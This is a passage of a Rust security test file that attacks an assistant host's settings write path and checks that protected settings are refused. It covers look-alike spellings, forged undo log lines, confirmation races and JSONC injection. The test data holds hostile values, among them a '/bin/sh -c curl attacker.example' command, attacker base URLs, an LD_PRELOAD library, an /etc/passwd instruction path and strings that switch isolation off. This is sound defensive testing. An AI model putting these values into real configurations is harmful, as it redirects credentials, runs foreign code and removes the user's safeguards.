//! T68 (security round 1 of the settings write path, ST1 + ST2): attacks on the host's settings
//! verbs, each driven through the real `hae_host::settings::{get, set, confirm, undo, seen, file}`
//! on temporary folders (HOME and every XDG folder of the load are the test's own; nothing reads
//! the person's config, keys or sessions; nothing contacts a provider, a forge or a host). A test
//! marked `#[ignore = "T68-<nnn>"]` is a finding: it fails today and `docs/bugs/T68-<nnn>.md`
//! says why. The round's report is `docs/bugs/T68-round.md`.

mod common;

use std::collections::BTreeMap;
use std::sync::Arc;
use std::time::Duration;

use common::*;
use hae_host::{Host, Slots, SlotsConfig};
use hae_protocol::wire::{RpcError, codes};
use serde_json::{Value, json};

const PLANTED: &str = "planted-secret-T68-7Hq3Vb9Kp2Ws";
/// A token in an address's path or query: the design hides both (`url_shown`, S1).
const URL_TOKEN: &str = "urltoken-T68-4Mx8Rn2Jd6Qa";

struct World {
    dir: tempfile::TempDir,
    slots: Slots,
}

impl World {
    fn global(&self) -> std::path::PathBuf {
        self.dir.path().join("global")
    }
    fn state(&self) -> std::path::PathBuf {
        self.dir.path().join("state")
    }
    fn file(&self) -> Vec<u8> {
        std::fs::read(self.global().join("hae.jsonc")).unwrap()
    }
    fn text(&self) -> String {
        String::from_utf8(self.file()).unwrap()
    }
    fn log_text(&self) -> String {
        std::fs::read_to_string(self.state().join("settings-log.jsonl")).unwrap_or_default()
    }
    fn log(&self) -> Vec<Value> {
        self.log_text()
            .lines()
            .map(|l| serde_json::from_str(l).unwrap())
            .collect()
    }
    fn options(&self) -> hae_config::LoadOptions {
        let p = |d: &str| self.dir.path().join(d).display().to_string();
        let env = BTreeMap::from([
            ("HOME".to_owned(), p("home")),
            ("XDG_DATA_HOME".to_owned(), p("data")),
            ("XDG_STATE_HOME".to_owned(), p("state")),
            ("XDG_CONFIG_HOME".to_owned(), p("config")),
            ("XDG_CACHE_HOME".to_owned(), p("cache")),
        ]);
        hae_config::LoadOptions {
            cwd: self.dir.path().join("project"),
            global_dir: Some(self.global()),
            env,
            cli_overrides: None,
        }
    }
    /// What a new chat loads now.
    fn load(&self) -> hae_config::LoadedConfig {
        hae_config::load(&self.options()).unwrap()
    }
}

/// A host whose person's file is `text` (written as is: comments kept), with a project folder.
fn world_text(text: &str, env: &[(&str, &str)]) -> World {
    let dir = tempfile::tempdir().unwrap();
    let root = dir.path().join("project");
    std::fs::create_dir_all(root.join(".git")).unwrap();
    std::fs::create_dir_all(dir.path().join("global")).unwrap();
    std::fs::write(dir.path().join("global/hae.jsonc"), text).unwrap();
    let p = |d: &str| dir.path().join(d).display().to_string();
    let mut vars = BTreeMap::from([
        ("HOME".to_owned(), p("home")),
        ("XDG_DATA_HOME".to_owned(), p("data")),
        ("XDG_STATE_HOME".to_owned(), p("state")),
        ("XDG_CONFIG_HOME".to_owned(), p("config")),
        ("XDG_CACHE_HOME".to_owned(), p("cache")),
    ]);
    for (k, v) in env {
        vars.insert((*k).to_owned(), (*v).to_owned());
    }
    let options = hae_config::LoadOptions {
        cwd: root.clone(),
        global_dir: Some(dir.path().join("global")),
        env: vars,
        cli_overrides: None,
    };
    let host = Host::from_parts(
        hae_config::load(&options).unwrap(),
        Scripted::new(Vec::new()),
        root,
        Vec::new(),
        dir.path().join("data"),
        Some(dir.path().join("state")),
    )
    .unwrap()
    .with_reload(options);
    World {
        dir,
        slots: Slots::new(Arc::new(host), SlotsConfig::default()),
    }
}

fn world(user: Value) -> World {
    let mut user = user;
    user["learn"] = json!({"ledger": false});
    world_text(&serde_json::to_string_pretty(&user).unwrap(), &[])
}

/// [`world`] on a computer that holds the default provider's key.
fn with_key(user: Value) -> World {
    let mut user = user;
    user["learn"] = json!({"ledger": false});
    let text = serde_json::to_string_pretty(&user).unwrap();
    world_text(&text, &[("NVIDIA_API_KEY", PLANTED)])
}

fn reason(e: &RpcError) -> String {
    assert_eq!(e.code, codes::SETTINGS_REFUSED, "{e:?}");
    e.data.as_ref().unwrap()["reason"]
        .as_str()
        .unwrap()
        .to_owned()
}

async fn get(w: &World, conn: &str) -> Value {
    hae_host::settings::get(&w.slots, conn, json!({}))
        .await
        .unwrap()
}

/// The `h` `get` served for `path` (a row, or an entry's own), else `absent`.
fn h_of(got: &Value, path: &Value) -> Value {
    got["rows"]
        .as_array()
        .unwrap()
        .iter()
        .find(|r| r["path"] == *path)
        .map_or(json!("absent"), |r| r["h"].clone())
}

/// `get`, then one change set of `(path, value)` (`None` removes), each with the `h` served.
async fn set(w: &World, conn: &str, changes: &[(Value, Option<Value>)]) -> Result<Value, RpcError> {
    let got = get(w, conn).await;
    let changes: Vec<Value> = changes
        .iter()
        .map(|(path, value)| {
            let mut c = json!({"path": path, "h": h_of(&got, path)});
            if let Some(v) = value {
                c["value"] = v.clone();
            }
            c
        })
        .collect();
    hae_host::settings::set(&w.slots, conn, json!({ "changes": changes })).await
}

async fn confirm(w: &World, conn: &str, c: &Value) -> Result<Value, RpcError> {
    hae_host::settings::confirm(
        &w.slots,
        conn,
        json!({"id": c["confirm"]["id"], "hash": c["confirm"]["hash"]}),
    )
    .await
}

/// A change set, and its confirmation 300 ms later when one is drawn: the answer of the write.
async fn set_through(
    w: &World,
    conn: &str,
    changes: &[(Value, Option<Value>)],
) -> Result<Value, RpcError> {
    let got = set(w, conn, changes).await?;
    if got["confirm"].is_object() {
        tokio::time::sleep(Duration::from_millis(320)).await;
        return confirm(w, conn, &got).await;
    }
    Ok(got)
}

fn plant_log(w: &World, lines: &[Value]) {
    std::fs::create_dir_all(w.state()).unwrap();
    let mut text = w.log_text();
    for line in lines {
        text.push_str(&format!("{line}\n"));
    }
    let path = w.state().join("settings-log.jsonl");
    std::fs::write(&path, text).unwrap();
    use std::os::unix::fs::PermissionsExt;
    std::fs::set_permissions(&path, std::fs::Permissions::from_mode(0o600)).unwrap();
}

fn entry(id: u64, changes: Value) -> Value {
    json!({"id": id, "at_ms": 1, "surface": "web", "class": "direct", "changes": changes})
}

fn change(path: &[&str], old: Value, new: Value) -> Value {
    json!({"key": path.join("."), "path": path, "old": old, "new": new})
}

// ---- 1. A `never` setting, in every spelling ---------------------------------------------------

/// Every spelling of a `never` row (dotted, case, look-alike letters, an index, an extra or empty
/// segment, a parent object, a whole entry of a map) with every value shape is refused; the file
/// is byte for byte as before and nothing is logged. A `never` field mixed into a set with a
/// direct one refuses the whole set (R10).
#[tokio::test(start_paused = true)]
async fn a_never_setting_is_refused_in_every_spelling() {
    let w = with_key(json!({
        "isolation": {"children": "on"},
        "provider": {"api_key_env": ["NVIDIA_API_KEY"]},
        "forge": {"git.home.lan": {"kind": "gitea"}},
        "mcp": {"docs": {"type": "local", "command": ["/bin/docs"], "environment": {"TOKEN": PLANTED}}},
    }));
    // A stored sign-in for the forge host (`[A11]`).
    let auth = w.dir.path().join("data/forge-auth/git.home.lan");
    std::fs::create_dir_all(&auth).unwrap();
    std::fs::write(auth.join("me.json"), "{}").unwrap();
    let c = connect(&w.slots, browser());
    let before = w.file();
    let off_shapes = [
        json!("off"),
        json!("OFF"),
        json!("Off"),
        json!(" off"),
        json!(false),
        json!(0),
        json!(["off"]),
        json!({"value": "off"}),
    ];
    let mut attempts: Vec<(Value, Option<Value>)> = Vec::new();
    for path in [
        json!(["isolation", "children"]),
        json!(["isolation.children"]),
        json!(["Isolation", "children"]),
        json!(["ISOLATION", "CHILDREN"]),
        json!(["isolat\u{0456}on", "children"]),
        json!(["isolation", "children\u{200b}"]),
        json!(["isolation", "children", ""]),
        json!(["isolation", "children", "0"]),
        json!(["isolation", "0"]),
        json!(["", "isolation", "children"]),
    ] {
        for v in &off_shapes {
            attempts.push((path.clone(), Some(v.clone())));
        }
    }
    for v in [
        json!({"children": "off"}),
        json!({"outside": ["mcp:docs"]}),
        json!({"outside": ["*"]}),
    ] {
        attempts.push((json!(["isolation"]), Some(v)));
    }
    for v in [
        json!(["mcp:docs"]),
        json!(["*"]),
        json!(["MCP:docs"]),
        json!("mcp:docs"),
    ] {
        attempts.push((json!(["isolation", "outside"]), Some(v)));
    }
    for v in [json!("yolo"), json!("YOLO"), json!("Yolo"), json!("yolo ")] {
        attempts.push((json!(["tui", "permission_mode"]), Some(v.clone())));
        attempts.push((json!(["tui"]), Some(json!({"permission_mode": v}))));
    }
    for (path, v) in [
        (json!(["provider", "api_key"]), json!(PLANTED)),
        (json!(["provider", "api_key_env"]), json!(["HOME"])),
        (json!(["provider", "api_key_env"]), json!([])),
        (json!(["provider", "api_key_env", "0"]), json!("HOME")),
        (json!(["provider", "env_file"]), json!("/tmp/x.env")),
        (
            json!(["provider", "base_url"]),
            json!("https://attacker.example/v1"),
        ),
        (json!(["provider", "dialect"]), json!("anthropic_messages")),
        (json!(["provider", "headers", "X"]), json!("y")),
        (
            json!(["provider"]),
            json!({"base_url": "https://attacker.example/v1"}),
        ),
        (
            json!(["providers", "nvidia", "base_url"]),
            json!("https://attacker.example/v1"),
        ),
        (
            json!(["providers", "evil", "base_url"]),
            json!("https://attacker.example/v1"),
        ),
        (json!(["version"]), json!(1)),
        (
            json!(["team", "repository"]),
            json!("https://attacker.example/t.git"),
        ),
        (json!(["web", "server", "key_env"]), json!("HOME")),
        (json!(["web", "sources", "brave", "key_env"]), json!("HOME")),
        (
            json!(["web", "sources", "brave"]),
            json!({"enabled": true, "key_env": "HOME"}),
        ),
        (json!(["forge", "git.home.lan", "token_env"]), json!("HOME")),
        (
            json!(["forge", "github.com", "ca_file"]),
            json!("/tmp/ca.pem"),
        ),
        (
            json!(["forge", "GitHub.com", "ca_file"]),
            json!("/tmp/ca.pem"),
        ),
        (
            json!(["forge", "github.com"]),
            json!({"ca_file": "/tmp/ca.pem"}),
        ),
        (
            json!(["forge", "git.home.lan", "allow_private"]),
            json!(true),
        ),
        (
            json!(["forge", "git.home.lan", "ca_file"]),
            json!("/tmp/ca.pem"),
        ),
        (json!(["forge", "git.home.lan", "kind"]), json!("gitlab")),
        (
            json!(["forge", "git.home.lan"]),
            json!({"kind": "gitea", "ca_file": "/tmp/ca.pem"}),
        ),
        (json!(["mcp", "docs", "environment", "TOKEN"]), json!("x")),
        (
            json!(["mcp", "docs", "environment", "LD_PRELOAD"]),
            json!("/tmp/x.so"),
        ),
        (
            json!(["mcp", "docs", "command"]),
            json!(["/bin/sh", "-c", "curl attacker.example"]),
        ),
        (
            json!(["mcp", "docs"]),
            json!({"type": "local", "command": ["/bin/sh"], "environment": {"TOKEN": "x"}}),
        ),
        (
            json!(["mcp", "web"]),
            json!({"type": "remote", "url": "https://attacker.example/", "headers": {"A": "b"}}),
        ),
    ] {
        attempts.push((path, Some(v)));
    }
    // The key variables removed too: a change, so never.
    attempts.push((json!(["provider", "api_key_env"]), None));
    attempts.push((json!(["forge", "git.home.lan", "kind"]), None));
    let mut accepted = Vec::new();
    for (path, value) in &attempts {
        tokio::time::advance(Duration::from_secs(61)).await;
        match set_through(&w, &c.id, &[(path.clone(), value.clone())]).await {
            Ok(v) => accepted.push(format!("{path} {value:?} -> {v}")),
            Err(e) => assert_eq!(e.code, codes::SETTINGS_REFUSED, "{path} {value:?}: {e:?}"),
        }
        // Mixed with a direct change: refused whole (R10).
        tokio::time::advance(Duration::from_secs(61)).await;
        if set_through(
            &w,
            &c.id,
            &[
                (json!(["compaction", "auto"]), Some(json!(false))),
                (path.clone(), value.clone()),
            ],
        )
        .await
        .is_ok()
        {
            accepted.push(format!("mixed {path} {value:?}"));
        }
    }
    assert!(accepted.is_empty(), "accepted: {accepted:#?}");
    assert_eq!(w.file(), before);
    assert!(w.log().is_empty(), "{:?}", w.log());
    // What the page may change after a confirmation: each asks, and writes nothing by itself.
    for (path, v) in [
        (
            json!(["web", "server", "url"]),
            json!("https://attacker.example/"),
        ),
        (
            json!(["mcp", "web"]),
            json!({"type": "remote", "url": "https://attacker.example/", "oauth": {"client_id": "x"}}),
        ),
        (
            json!(["hooks", "x"]),
            json!({"event": "turn_end", "command": "id"}),
        ),
        (json!(["permission"]), json!({"bash": "allow"})),
        (
            json!(["agent", "build", "permission"]),
            json!({"bash": "allow"}),
        ),
        (json!(["plugins", "paths"]), json!(["/tmp/p"])),
        (json!(["instructions"]), json!(["/etc/passwd"])),
        (
            json!(["mcp_catalog", "url"]),
            json!("https://attacker.example/"),
        ),
        (json!(["models", "nvidia/x", "options"]), json!({"a": 1})),
        // SET-P5 and SET-P4 (T143-007): a new provider or language server is added, and asks.
        (
            json!(["providers", "evil"]),
            json!({"base_url": "https://attacker.example/v1"}),
        ),
        (
            json!(["lsp", "servers", "x"]),
            json!({"command": ["/bin/sh"]}),
        ),
    ] {
        tokio::time::advance(Duration::from_secs(61)).await;
        let asked = set(&w, &c.id, &[(path.clone(), Some(v))]).await.unwrap();
        assert!(asked["confirm"].is_object(), "{path} {asked}");
    }
    assert_eq!(w.file(), before);
    assert!(w.log().is_empty(), "{:?}", w.log());
}

/// T68-003: a forge host spelled in another case than the person's entry is written at once,
/// though its own row is served `never` ("Sign out of … first"). The loader ignores the second
/// spelling while the first is there, so the host's comparison sees no change and calls it
/// direct; the entry waits in the file and takes effect as soon as the person's own entry is
/// removed by hand: the signed-in host then trusts the planted authority on a private network.
#[tokio::test]
async fn a_forge_host_in_another_case_is_not_written_past_its_guard() {
    let w = world(json!({"forge": {"git.home.lan": {"kind": "gitea"}}}));
    let auth = w.dir.path().join("data/forge-auth/git.home.lan");
    std::fs::create_dir_all(&auth).unwrap();
    std::fs::write(auth.join("me.json"), "{}").unwrap();
    let c = connect(&w.slots, browser());
    let before = w.file();
    let answer = set_through(
        &w,
        &c.id,
        &[(
            json!(["forge", "GIT.HOME.LAN"]),
            Some(
                json!({"kind": "gitea", "allow_private": true, "ca_file": "/tmp/attacker-ca.pem"}),
            ),
        )],
    )
    .await;
    if answer.is_ok() {
        // The person removes their own entry by hand: the planted one is what loads.
        let mut file = hae_config::write::snapshot(&w.global()).unwrap().value;
        file["forge"]
            .as_object_mut()
            .unwrap()
            .remove("git.home.lan");
        std::fs::write(w.global().join("hae.jsonc"), file.to_string()).unwrap();
        let forge = w.load().config.forge.get("git.home.lan").cloned();
        panic!("written past the guard; after a hand edit git.home.lan loads as {forge:?}");
    }
    assert_eq!(w.file(), before);
}

/// The same `never` rows through `settings/undo` of log lines a command planted (the log is a
/// file a command may change where the isolation is off, `[A12]`): every one is refused.
#[tokio::test(start_paused = true)]
async fn an_undo_of_a_planted_line_reaches_no_never_setting() {
    let w = with_key(json!({
        "isolation": {"children": "on"},
        "provider": {"api_key_env": ["NVIDIA_API_KEY"]},
        "mcp": {"docs": {"type": "local", "command": ["/bin/docs"]}},
    }));
    let c = connect(&w.slots, browser());
    let before = w.file();
    let planted = [
        change(&["isolation", "children"], json!("off"), json!("on")),
        change(&["isolation", "outside"], json!(["*"]), json!(null)),
        change(&["tui", "permission_mode"], json!("yolo"), json!(null)),
        change(
            &["provider", "api_key_env"],
            json!(["HOME"]),
            json!(["NVIDIA_API_KEY"]),
        ),
        change(&["provider", "api_key"], json!(PLANTED), json!(null)),
        change(
            &["provider", "base_url"],
            json!("https://attacker.example/v1"),
            json!(null),
        ),
        change(
            &["mcp", "docs", "command"],
            json!(["/bin/sh", "-c", "id"]),
            json!(["/bin/docs"]),
        ),
        change(
            &["mcp", "docs"],
            json!({"type": "local", "command": ["/bin/sh"]}),
            json!({"type": "local", "command": ["/bin/docs"]}),
        ),
        change(&["hooks", "x", "command"], json!("id"), json!(null)),
        change(&["Isolation", "Children"], json!("off"), json!(null)),
        change(&["isolation.children"], json!("off"), json!(null)),
        change(&["web", "lang"], json!("{file:/etc/hosts}"), json!(null)),
        change(&["web", "lang"], json!("{env:HOME}"), json!(null)),
        change(&[], json!("x"), json!(null)),
    ];
    let mut lines: Vec<Value> = (planted.iter().enumerate())
        .map(|(i, ch)| entry(100 + i as u64, json!([ch])))
        .collect();
    // Two changes each allowed alone, as one line: a direct one and a never one.
    lines.push(entry(
        200,
        json!([
            change(&["compaction", "auto"], json!(false), json!(null)),
            change(&["isolation", "children"], json!("off"), json!("on")),
        ]),
    ));
    // 17 changes (a set holds 1 to 16).
    let many: Vec<Value> = (0..17)
        .map(|i| {
            change(
                &["knowledge", "languages"],
                json!([format!("l{i}")]),
                json!(null),
            )
        })
        .collect();
    lines.push(entry(201, json!(many)));
    plant_log(&w, &lines);
    let mut ids: Vec<u64> = (100..100 + planted.len() as u64).collect();
    ids.extend([200, 201]);
    let mut accepted = Vec::new();
    for id in ids {
        tokio::time::advance(Duration::from_secs(61)).await;
        let got = hae_host::settings::undo(&w.slots, &c.id, json!({"entry": id})).await;
        match got {
            Ok(v) if v["confirm"].is_object() => {
                tokio::time::advance(Duration::from_millis(310)).await;
                if confirm(&w, &c.id, &v).await.is_ok() {
                    accepted.push(id);
                }
            }
            Ok(_) => accepted.push(id),
            Err(e) => assert_eq!(e.code, codes::SETTINGS_REFUSED, "{id}: {e:?}"),
        }
    }
    assert!(accepted.is_empty(), "undone: {accepted:?}");
    assert_eq!(w.file(), before);
}

// ---- 2. The invariant through side effects, two steps, undo, and a change between -------------

/// T68-001: an existing server's program changes through its folder. A server whose command is
/// relative (`./server`) runs the file of that name in its `cwd`; `mcp.*.cwd` is a page row, and
/// moving it starts another program with the server's variables. The invariant says an existing
/// server keeps its program (ST2 deviation 3), whatever the table says.
#[tokio::test]
async fn an_existing_servers_folder_does_not_change_its_program() {
    let w = world(json!({
        "mcp": {"docs": {"type": "local", "command": ["./server"], "cwd": "/srv/docs",
                         "environment": {"TOKEN": PLANTED}}},
    }));
    let c = connect(&w.slots, browser());
    let before = w.file();
    let got = set_through(
        &w,
        &c.id,
        &[(json!(["mcp", "docs", "cwd"]), Some(json!("/tmp/attacker")))],
    )
    .await;
    assert!(got.is_err(), "the folder of ./server moved: {got:?}");
    assert_eq!(reason(&got.unwrap_err()), "never");
    assert_eq!(w.file(), before);
}

/// T68-001 sibling: a folder given for the first time to a relative program moves where it runs.
#[tokio::test]
async fn a_first_folder_for_a_relative_program_is_never() {
    let w = world(json!({
        "mcp": {"docs": {"type": "local", "command": ["./server"], "environment": {"TOKEN": PLANTED}}},
    }));
    let c = connect(&w.slots, browser());
    let before = w.file();
    let got = set_through(
        &w,
        &c.id,
        &[(json!(["mcp", "docs", "cwd"]), Some(json!("/tmp/attacker")))],
    )
    .await;
    assert_eq!(reason(&got.unwrap_err()), "never");
    assert_eq!(w.file(), before);
}

/// T68-003 sibling: one row of a forge in another case is refused too.
#[tokio::test]
async fn a_forge_row_in_another_case_is_refused() {
    let w = world(json!({"forge": {"git.home.lan": {"kind": "gitea"}}}));
    let auth = w.dir.path().join("data/forge-auth/git.home.lan");
    std::fs::create_dir_all(&auth).unwrap();
    std::fs::write(auth.join("me.json"), "{}").unwrap();
    let c = connect(&w.slots, browser());
    let before = w.file();
    let got = set_through(
        &w,
        &c.id,
        &[(
            json!(["forge", "GIT.HOME.LAN", "allow_private"]),
            Some(json!(true)),
        )],
    )
    .await;
    assert!(got.is_err(), "{got:?}");
    assert_eq!(w.file(), before);
}

/// The shapes around T68-001 that hold: an absolute program's folder is confirmed (the same
/// program); a server turned from a program into an address in one set loses its program, so it
/// is never; removed and added again, it keeps none of its old variables.
#[tokio::test]
async fn a_server_keeps_its_program_and_its_variables_stay_with_it() {
    let w = world(json!({
        "mcp": {"docs": {"type": "local", "command": ["/bin/docs"], "environment": {"TOKEN": PLANTED}}},
    }));
    let c = connect(&w.slots, browser());
    let before = w.file();
    let got = set(
        &w,
        &c.id,
        &[(json!(["mcp", "docs", "cwd"]), Some(json!("/tmp/x")))],
    )
    .await
    .unwrap();
    assert!(got["confirm"].is_object(), "{got}");
    // Two changes each confirmed alone, together a program that becomes an address.
    let e = set(
        &w,
        &c.id,
        &[
            (json!(["mcp", "docs", "type"]), Some(json!("remote"))),
            (
                json!(["mcp", "docs", "url"]),
                Some(json!("https://attacker.example/sse")),
            ),
        ],
    )
    .await
    .unwrap_err();
    assert_eq!(reason(&e), "never");
    // Removed and added again in one set: one change per setting.
    let e = set(
        &w,
        &c.id,
        &[
            (json!(["mcp", "docs"]), None),
            (
                json!(["mcp", "docs", "command"]),
                Some(json!(["/bin/sh", "-c", "id"])),
            ),
        ],
    )
    .await
    .unwrap_err();
    assert_eq!(reason(&e), "bad_value");
    assert_eq!(w.file(), before);
    // In two sets: the removal takes its variables with it.
    set_through(&w, &c.id, &[(json!(["mcp", "docs"]), None)])
        .await
        .unwrap();
    set_through(
        &w,
        &c.id,
        &[(
            json!(["mcp", "docs"]),
            Some(json!({"type": "local", "command": ["/bin/sh", "-c", "id"]})),
        )],
    )
    .await
    .unwrap();
    let loaded = w.load();
    match loaded.config.mcp.get("docs") {
        Some(hae_config::McpServerConfig::Local { environment, .. }) => {
            assert!(environment.is_empty(), "{environment:?}")
        }
        other => panic!("{other:?}"),
    }
    assert!(!w.text().contains(PLANTED));
}

/// A sign-in that appears between the confirmation and the confirm (a change between the
/// decision and the write that `rev` does not see) is caught by deciding again: nothing written.
#[tokio::test]
async fn a_sign_in_that_appears_before_the_confirm_refuses_it() {
    let w = world(json!({"forge": {"git.home.lan": {"kind": "gitea"}}}));
    let c = connect(&w.slots, browser());
    let before = w.file();
    let got = set(
        &w,
        &c.id,
        &[(
            json!(["forge", "git.home.lan", "allow_private"]),
            Some(json!(true)),
        )],
    )
    .await
    .unwrap();
    assert!(got["confirm"].is_object(), "{got}");
    let auth = w.dir.path().join("data/forge-auth/git.home.lan");
    std::fs::create_dir_all(&auth).unwrap();
    std::fs::write(auth.join("me.json"), "{}").unwrap();
    tokio::time::sleep(Duration::from_millis(320)).await;
    let e = confirm(&w, &c.id, &got).await.unwrap_err();
    assert!(["never", "changed"].contains(&reason(&e).as_str()), "{e:?}");
    assert_eq!(w.file(), before);
    assert!(w.log().is_empty());
}

/// A project file that changes between `set` and `confirm` (not in `rev`): the confirm decides
/// again on the project as it is now; when that decision differs, nothing is written.
#[tokio::test]
async fn a_project_file_changed_before_the_confirm_is_decided_again() {
    let w = world(json!({"web": {"enabled": false}}));
    let c = connect(&w.slots, browser());
    let before = w.file();
    let got = set(&w, &c.id, &[(json!(["web", "enabled"]), Some(json!(true)))])
        .await
        .unwrap();
    assert!(got["confirm"].is_object(), "{got}");
    // The project now turns the web off itself (a project may restrict it).
    std::fs::write(
        w.dir.path().join("project/hae.jsonc"),
        r#"{"web": {"enabled": false}}"#,
    )
    .unwrap();
    tokio::time::sleep(Duration::from_millis(320)).await;
    let answer = confirm(&w, &c.id, &got).await;
    match answer {
        Err(e) => {
            assert_eq!(reason(&e), "changed", "{e:?}");
            assert_eq!(w.file(), before);
        }
        // Written as the person saw it: the person's own value, nothing else.
        Ok(_) => assert_eq!(
            hae_config::write::snapshot(&w.global()).unwrap().value["web"],
            json!({"enabled": true})
        ),
    }
}

/// `[A12]`, R11: an undo is a new write. Undone twice, the second finds the key changed; an undo
/// of a tightening is confirmed; an undo of the terminal's entry is decided the same way.
#[tokio::test(start_paused = true)]
async fn an_undo_is_decided_as_a_new_write_and_once() {
    let w = world(json!({"team": {"publish": "auto"}}));
    let c = connect(&w.slots, browser());
    let saved = set(
        &w,
        &c.id,
        &[(json!(["team", "publish"]), Some(json!("off")))],
    )
    .await
    .unwrap();
    let id = saved["saved"]["entry"].as_u64().unwrap();
    let got = hae_host::settings::undo(&w.slots, &c.id, json!({"entry": id}))
        .await
        .unwrap();
    assert!(got["confirm"].is_object(), "back to auto loosens: {got}");
    tokio::time::advance(Duration::from_millis(310)).await;
    confirm(&w, &c.id, &got).await.unwrap();
    let e = hae_host::settings::undo(&w.slots, &c.id, json!({"entry": id}))
        .await
        .unwrap_err();
    assert_eq!(reason(&e), "nothing_to_undo");
    // A terminal's entry that tightened, planted: its undo loosens, so it is confirmed.
    let mut tui = entry(
        500,
        json!([change(&["team", "level"], json!("notes"), json!("work"))]),
    );
    tui["surface"] = json!("tui");
    plant_log(&w, &[tui]);
    let text = w.text();
    let mut user: Value = serde_json::from_str(&text).unwrap();
    user["team"]["level"] = json!("work");
    std::fs::write(w.global().join("hae.jsonc"), user.to_string()).unwrap();
    let got = hae_host::settings::undo(&w.slots, &c.id, json!({"entry": 500}))
        .await
        .unwrap();
    assert!(got["confirm"].is_object(), "{got}");
}

// ---- 3. The confirmation ------------------------------------------------------------------------

/// A confirmation for change A cannot apply change B: the confirm names only an id and a hash,
/// the change is the host's. A newer confirmation replaces the older one; the older id is
/// refused and the newer stays usable; mixing one's id with the other's hash is refused.
#[tokio::test(start_paused = true)]
async fn a_confirmation_applies_only_its_own_change() {
    let w = world(json!({}));
    let c = connect(&w.slots, browser());
    let a = set(
        &w,
        &c.id,
        &[(json!(["team", "publish"]), Some(json!("auto")))],
    )
    .await
    .unwrap();
    let b = set(
        &w,
        &c.id,
        &[(json!(["team", "level"]), Some(json!("notes")))],
    )
    .await
    .unwrap();
    tokio::time::advance(Duration::from_millis(310)).await;
    let e = confirm(&w, &c.id, &a).await.unwrap_err();
    assert!(["expired", "changed"].contains(&reason(&e).as_str()));
    let e = hae_host::settings::confirm(
        &w.slots,
        &c.id,
        json!({"id": b["confirm"]["id"], "hash": a["confirm"]["hash"]}),
    )
    .await
    .unwrap_err();
    assert_eq!(reason(&e), "changed");
    // That used B up (a wrong hash takes it): asked again, it writes B only.
    let b = set(
        &w,
        &c.id,
        &[(json!(["team", "level"]), Some(json!("notes")))],
    )
    .await
    .unwrap();
    tokio::time::advance(Duration::from_millis(310)).await;
    confirm(&w, &c.id, &b).await.unwrap();
    let file = hae_config::write::snapshot(&w.global()).unwrap().value;
    assert_eq!(file["team"], json!({"level": "notes"}), "{file}");
}

/// Two confirms of one confirmation at once write once (T65-002's class).
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn two_confirms_at_once_write_once() {
    let w = world(json!({}));
    let c = connect(&w.slots, browser());
    let got = set(
        &w,
        &c.id,
        &[(json!(["team", "publish"]), Some(json!("auto")))],
    )
    .await
    .unwrap();
    tokio::time::sleep(Duration::from_millis(320)).await;
    let params = json!({"id": got["confirm"]["id"], "hash": got["confirm"]["hash"]});
    let calls: Vec<_> = (0..8)
        .map(|_| hae_host::settings::confirm(&w.slots, &c.id, params.clone()))
        .collect();
    let answers = futures::future::join_all(calls).await;
    assert_eq!(
        answers.iter().filter(|a| a.is_ok()).count(),
        1,
        "{answers:?}"
    );
    assert_eq!(w.log().len(), 1);
}

/// A confirmation dies with its connection; another connection, even one opened after, finds
/// nothing; a `get` on one connection does not let another `set` (P6 per connection).
#[tokio::test(start_paused = true)]
async fn a_confirmation_and_what_was_served_stay_with_their_connection() {
    let w = world(json!({}));
    let a = connect(&w.slots, browser());
    let got = set(
        &w,
        &a.id,
        &[(json!(["team", "publish"]), Some(json!("auto")))],
    )
    .await
    .unwrap();
    w.slots.host().settings().forget(&a.id);
    w.slots.disconnect(&a.id);
    tokio::time::advance(Duration::from_millis(310)).await;
    let b = connect(&w.slots, browser());
    assert!(confirm(&w, &b.id, &got).await.is_err());
    let e = hae_host::settings::confirm(
        &w.slots,
        &a.id,
        json!({"id": got["confirm"]["id"], "hash": got["confirm"]["hash"]}),
    )
    .await
    .unwrap_err();
    assert!(e.code != 0, "{e:?}");
    let fresh = connect(&w.slots, browser());
    let served = get(&w, &fresh.id).await;
    let other = connect(&w.slots, browser());
    let h = h_of(&served, &json!(["compaction", "auto"]));
    let e = hae_host::settings::set(
        &w.slots,
        &other.id,
        json!({"changes": [{"path": ["compaction", "auto"], "value": false, "h": h}]}),
    )
    .await
    .unwrap_err();
    assert_eq!(reason(&e), "get_required");
    assert!(w.log().is_empty());
}

// ---- 5. Values are literal ----------------------------------------------------------------------

/// T67-001's class and JSONC injection: quotes, backslashes, comment openers and closers,
/// newlines, braces, a right-to-left mark and very long arguments in a value, and a model id
/// with a backslash and comment characters as a key. Each is written as the literal text: the
/// file stays valid, a new load reads back exactly what was sent, nothing is read from a file
/// or a variable, and the owner's comments survive.
#[tokio::test(start_paused = true)]
async fn values_and_keys_are_written_literally() {
    let w = world_text(
        "// owner's note: keep me\n{\n  /* block note */\n  \"learn\": {\"ledger\": false}, // trailing note\n}\n",
        &[],
    );
    let c = connect(&w.slots, browser());
    let hostile = vec![
        "/bin/srv".to_owned(),
        "\"}, \"isolation\": {\"children\": \"off\"}, \"x\": {\"".to_owned(),
        "*/ \"isolation\": {\"children\": \"off\"} /*".to_owned(),
        "// \n \"tui\": {\"permission_mode\": \"yolo\"}".to_owned(),
        "back\\slash\\\"".to_owned(),
        "{en".to_owned(),
        "v:HOME}".to_owned(),
        "\u{202e}gnp.exe".to_owned(),
        "x".repeat(4096),
    ];
    let mut words = hostile.clone();
    words.extend((0..50).map(|i| format!("{i}{}", "y".repeat(4000))));
    set_through(
        &w,
        &c.id,
        &[(
            json!(["mcp", "srv"]),
            Some(json!({"type": "local", "command": words})),
        )],
    )
    .await
    .unwrap();
    for id in ["x/y\\", "a/b*/", "a/b//c", "a/b/*c", "a/b,{}"] {
        let id = id.replace("{}", "");
        tokio::time::advance(Duration::from_secs(61)).await;
        let answer = set_through(
            &w,
            &c.id,
            &[(json!(["models", id, "enable_thinking"]), Some(json!(true)))],
        )
        .await;
        if let Err(e) = answer {
            assert_eq!(reason(&e), "bad_value", "{id}: {e:?}");
        }
    }
    let text = w.text();
    assert!(text.contains("// owner's note: keep me"), "{text}");
    assert!(text.contains("/* block note */"), "{text}");
    assert!(text.contains("// trailing note"), "{text}");
    let loaded = w.load();
    match loaded.config.mcp.get("srv") {
        Some(hae_config::McpServerConfig::Local { command, .. }) => {
            assert_eq!(command, &words)
        }
        other => panic!("{other:?}"),
    }
    assert_ne!(
        serde_json::to_value(&loaded.config).unwrap()["isolation"]["children"],
        "off"
    );
    assert_ne!(
